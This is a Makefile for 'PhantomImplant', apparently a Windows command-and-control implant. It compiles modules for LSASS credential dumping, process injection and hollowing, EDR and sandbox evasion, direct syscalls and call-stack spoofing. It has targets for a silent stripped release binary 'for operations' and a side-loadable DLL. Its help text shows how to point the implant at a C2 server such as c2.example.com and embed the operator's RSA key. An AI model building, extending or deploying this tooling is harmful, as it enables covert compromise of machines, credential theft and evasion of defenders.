# PhantomImplant - Build System
#
# Two build modes:
#   make debug   - Test mode with console output (for development)
#   make release - Silent implant, no console window (for operations)

CC          = x86_64-w64-mingw32-gcc
NASM        = nasm
STRIP       = x86_64-w64-mingw32-strip
CFLAGS      = -Wall -O2 -Iinclude
LDFLAGS     = -lntdll -lbcrypt -lwinhttp -lcrypt32 -liphlpapi -lws2_32 -lgdi32 -lshlwapi -ldbghelp -ladvapi32
BUILD_DIR   = build

PROFILE      ?= default
PROFILE_YAML ?= ../phantom/configs/profiles/$(PROFILE).yaml
C2_URL       ?=
C2_FALLBACK_URLS ?=
WORKING_TIME ?=

ifneq ($(C2_URL),)
CFLAGS += -DC2_SERVER_URL='"$(C2_URL)"'
endif
ifneq ($(C2_FALLBACK_URLS),)
CFLAGS += -DC2_FALLBACK_URLS='"$(C2_FALLBACK_URLS)"'
endif
ifneq ($(WORKING_TIME),)
CFLAGS += -DC2_WORKING_TIME='"$(WORKING_TIME)"'
endif

# Build identifier embedded in the binary (short git SHA, -dirty if modified).
GIT_SHA  := $(shell git rev-parse --short HEAD 2>/dev/null)
BUILD_ID := unknown
ifneq ($(GIT_SHA),)
GIT_DIRTY := $(shell git status --porcelain 2>/dev/null | head -1)
ifneq ($(strip $(GIT_DIRTY)),)
BUILD_ID := $(GIT_SHA)-dirty
else
BUILD_ID := $(GIT_SHA)
endif
endif
CFLAGS += -DIMPLANT_GIT_SHA='"$(BUILD_ID)"'

SRC         = src/api.c src/syscalls.c src/crypto.c src/injection.c \
              src/hollowing.c src/lsass.c src/transport.c src/msgpack.c src/evasion.c \
              src/edr.c src/callstack.c src/sandbox.c src/main.c
ASM_SRC     = asm/syscalls.asm
ASM_OBJ     = $(BUILD_DIR)/syscalls.obj
SPOOF_SRC   = asm/spoof.asm
SPOOF_OBJ   = $(BUILD_DIR)/spoof.obj

.PHONY: all debug release dll profile clean hashgen gen-hashes help

DLL_NAME ?= phantom
DEF_FILE ?=

# Default target
all: debug

# =============================================
# Profile header (register/checkin URIs + User-Agent)
# =============================================
profile:
	@python3 scripts/gen_profile.py "$(PROFILE_YAML)" include/profile.h "$(C2_URL)" "$(C2_FALLBACK_URLS)"

# =============================================
# Debug build: console output, test harness
# =============================================
debug: profile $(ASM_OBJ) $(SPOOF_OBJ) | $(BUILD_DIR)
	@echo "[*] Building PhantomImplant (DEBUG mode)..."
	$(CC) $(CFLAGS) -DDEBUG_MODE $(SRC) $(ASM_OBJ) $(SPOOF_OBJ) -o $(BUILD_DIR)/phantom-implant-debug.exe $(LDFLAGS)
	@echo "[+] Debug build: $(BUILD_DIR)/phantom-implant-debug.exe"
	@ls -lh $(BUILD_DIR)/phantom-implant-debug.exe

# =============================================
# Release build: silent, no console, stripped
# =============================================
release: profile $(ASM_OBJ) $(SPOOF_OBJ) | $(BUILD_DIR)
	@echo "[*] Building PhantomImplant (RELEASE mode)..."
	$(CC) $(CFLAGS) -mwindows $(SRC) $(ASM_OBJ) $(SPOOF_OBJ) -o $(BUILD_DIR)/phantom-implant.exe $(LDFLAGS) -s
	$(STRIP) $(BUILD_DIR)/phantom-implant.exe 2>/dev/null || true
	@echo "[+] Release build: $(BUILD_DIR)/phantom-implant.exe"
	@ls -lh $(BUILD_DIR)/phantom-implant.exe

# =============================================
# DLL build: side-loadable proxy (DllMain entry)
# =============================================
dll: profile $(ASM_OBJ) $(SPOOF_OBJ) | $(BUILD_DIR)
	@echo "[*] Building PhantomImplant DLL ($(DLL_NAME).dll)..."
	$(CC) $(CFLAGS) -DDLL_MODE -shared $(SRC) $(ASM_OBJ) $(SPOOF_OBJ) $(DEF_FILE) -o $(BUILD_DIR)/$(DLL_NAME).dll $(LDFLAGS) -s
	@ls -lh $(BUILD_DIR)/$(DLL_NAME).dll

# =============================================
# Assemble NASM syscall stubs
# =============================================
$(ASM_OBJ): $(ASM_SRC) | $(BUILD_DIR)
	@echo "[*] Assembling syscall stubs..."
	$(NASM) -f win64 $(ASM_SRC) -o $(ASM_OBJ)

$(SPOOF_OBJ): $(SPOOF_SRC) | $(BUILD_DIR)
	@echo "[*] Assembling call-stack spoofing stub..."
	$(NASM) -f win64 $(SPOOF_SRC) -o $(SPOOF_OBJ)

# =============================================
# Hash generator utility (runs on Linux)
# =============================================
hashgen: | $(BUILD_DIR)
	gcc src/hashgen.c -o $(BUILD_DIR)/hashgen-linux
	@echo "[+] Hash generator: $(BUILD_DIR)/hashgen-linux"

gen-hashes: hashgen
	@echo ""
	@./$(BUILD_DIR)/hashgen-linux
	@echo ""
	@echo "Copy the output above into include/common.h"

$(BUILD_DIR):
	mkdir -p $(BUILD_DIR)

clean:
	rm -rf $(BUILD_DIR)

# =============================================
# Help
# =============================================
help:
	@echo ""
	@echo "  PhantomImplant Build System"
	@echo "  =========================="
	@echo ""
	@echo "  Build targets:"
	@echo "    make debug      Build with console output (for testing)"
	@echo "    make release    Build silent implant (for operations)"
	@echo "    make hashgen    Build hash generator utility"
	@echo "    make gen-hashes Print API/module/syscall hashes"
	@echo "    make clean      Remove build artifacts"
	@echo ""
	@echo "  Configuration:"
	@echo "    1. make release C2_URL=https://c2.example.com[,https://backup...]"
	@echo "       (or edit C2_SERVER_URL in src/main.c; C2_FALLBACK_URLS adds backups)"
	@echo "    2. Embed your server's RSA public key in g_ServerPubKeyDer[]"
	@echo "    3. Build: make release"
	@echo ""
	@echo "  MSVC Build (Windows):"
	@echo "    ml64 /c /Fo build\\syscalls.obj asm\\syscalls.asm"
	@echo "    cl /O2 /Iinclude src\\*.c build\\syscalls.obj /Fe:build\\phantom-implant.exe"
	@echo "       /link bcrypt.lib winhttp.lib crypt32.lib ntdll.lib /SUBSYSTEM:WINDOWS"
	@echo ""
